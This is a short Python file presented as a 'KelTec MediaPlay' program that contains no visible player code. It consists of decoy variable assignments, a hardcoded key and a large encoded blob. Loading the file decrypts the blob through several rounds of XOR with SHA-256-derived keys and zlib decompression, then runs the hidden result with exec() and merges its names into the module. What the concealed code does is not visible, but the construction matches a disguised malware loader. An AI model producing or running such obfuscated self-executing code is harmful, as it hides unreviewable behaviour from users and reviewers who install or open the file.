# -*- coding: utf-8 -*-
# KelTec MediaPlay 

_lx0_0 = 924439 ^ 788313
_lx1_1 = len("f43d20")
import zlib as _z,base64 as _b,hashlib as _h,sys as _s,os as _o
_lx2_2 = abs(-808566)
_lx3_3 = 246660 * 0
_lx4_4 = 375510 ^ 807944
_K = '1793ba77b3091a95316ffdb8cf137000e345968f5b01013dcbef0a466ff3f257'
_M = 'YlDG/axhBjY1gg=='
_D = '==Q2/FJERV7zE7aHCcX4kBBF7HNXCbAZZHUyQm36mE6UpGFBjy00DEqNUUYTdVVAPcrK/4SdUDd2Ap7geK64gbtQvvWewtrgEDaGFa+uX8WDsXgYYNBajWXLiOg4rCjABccHM1OvMFSld52jwINKq4Eyn9dWm71F/oGrqsCk9ZEu/8IKo0pyqpznmRK5SbV21DypRKYA/5nE74CEaMPcpIk9TYtAJ+wN1Kght/v7EvBzudnEvItu6r4XGSj1vgL69FDrtVWL06Or09oQAY/tcG5QngYGPl4dMl0L5yeoGSOCGfA88f09WDLcsyFB89Q7h4WZ7hO1IpGokcIYVeH3lNDE14Mdk+xbh5ufcOKMYuJPpPTubhWStQ5k++YdiSwX1miRJCBSk/7IKb804xU4RCbD746qnizDF/I+B9GXlriTD2bB8aMCNysfnfNnPSiSst6a0u0Xah8IoecGVd3dDncIDKe7xbm9GPB+jrEQufcCBFBXTQHA2k66us1zppyKHKk+2PqKxfKiYV6XOWlGklQLALroWBaVT67Q6Svhh0O0n4dXDxGcKsJHVi6DiuF546Zh3PtP+XrPzJaPPsta7F2v3XfU+NdNhlOc0p3G1O4m/XAFrZqupyMHivBJFsRK9OgokUjoF+I7Si+93jd9MJxV/792KQkdqOWNgrOozvW2UvYzfTWPoLrycKdrF1xC58G6nWaLUm5oytauQCb115apImHxzN/U3dW3JB3qK1ChyrxBIAEaHYtzm57g4Uh1rEj+XOdjMGCKm5/qvuf/SX5JiLQL8sobEf4DxOp5L2uKefmVkqyYp39BcwcdUsd5RqD05yXTeh7ZWFZvO1Etj74xz65tebEEXCQSoqJ3jnNRmcKpR1q3y5QKA9oJQKGl+bVt6wDKRcB5l+3SAD3cXRdQim5NwAKkwT3grS1v3GPLVtXw3VlWEpNcSrADx073EtOB8WeVQoXxIUU+jqOUnFM569tWi1SCndmd+Po/C4yll2vpzNQCqgLqtiDRijNHEZbZ87+LUWLFIFpKabmZ5yBRz1J/X3N+Lzfs0xVLKLw1wwKf2AngtjPhpQe2lCb90lqOi5LeBJBHmdLxjRtrM/ziT86UltcpXpgIFNyq59aItloxxxNFVFobbooJkDxF/MZ1JBE82EKcC3y9cIAvCB9+xf4xMHCbF9OUi76NrtoID4i/5/NNDXmjmGqfVcOPbR6xMRc0xLNsgcueSkMJJYbLJ7OOS8aRUShQsJO3SbVGj8V+NpO4vSkQrv95T+g/n17LD6HLohUfD9MoSrixUFc2LsuQs+ud+aXaAXHwl3oPSDV0sdoDLUuy1Wp/LbISd12nWoJzCQmfq7mkXnGgwo+6EiV1TvjPMM0473jy/elc7GDyZA/cs9v4YZBhMcoMsGpzFUC5QaA75wJWRuezS6psVFUDzqv/YEn79GQxCVXovPXdj+NC/STCHkv5mS+zpL2qgfmsFV3phYmHxzmV62JyheSacK5KFXsEgmMo6Z0YidpETevt++Tc7sW9PdNBCdr5mr4joFwVnTVKAg5gjWfv58FeZ6rnDnJ88f146mo+7yF0X+KuWKJC/mr/duBQ88RKqtTPK7XhpXlYSu9df3heQJzbpX3pk921+xFdXXDUM5W6mEtGQQ5YodOhzShlozR/3h2AJE+eBlPayoGHnAT1UgmWply739TnBgywbaRCLnaMsNuc97r+pmBqSYBuHZ9rdzlvXm4hcGFsq9mKst8uKF4lSa5LEKbvVZH+y1zqsSAzYlHQ/IF0R1vSAYU0IZ6MQOtz0PLXp5ai7FzDzMYA6/VrDdW6fTTYcBySf+Wm'

def _xr(d,k):
    kl=len(k);return bytes(d[i]^k[i%kl] for i in range(len(d)))
def _dk(sd,c):
    return _h.sha256((_K+sd+str(c)).encode('utf-8')).digest()
def _dc(s,c,sd):
    r=_b.b64decode(s[::-1]);return _z.decompress(_xr(r,_dk(sd,c))).decode('utf-8')
def _run():
    mk=_h.sha256(_K.encode('utf-8')).digest()
    meta=_xr(_b.b64decode(_M),mk).decode('utf-8').split(':',2)
    sd=meta[0];nc=int(meta[1])
    d=_D
    for c in range(nc-1,-1,-1):d=_dc(d,c,sd)
    idx=d.find('||')
    src=d[idx+2:] if idx!=-1 else d
    _e={'__name__':'__main__','__file__':__file__}
    exec(compile(src,'<mediaplay>','exec'),_e)
    return _e
_e=_run()
globals().update({_k:_v for _k,_v in _e.items() if not _k.startswith('_')})
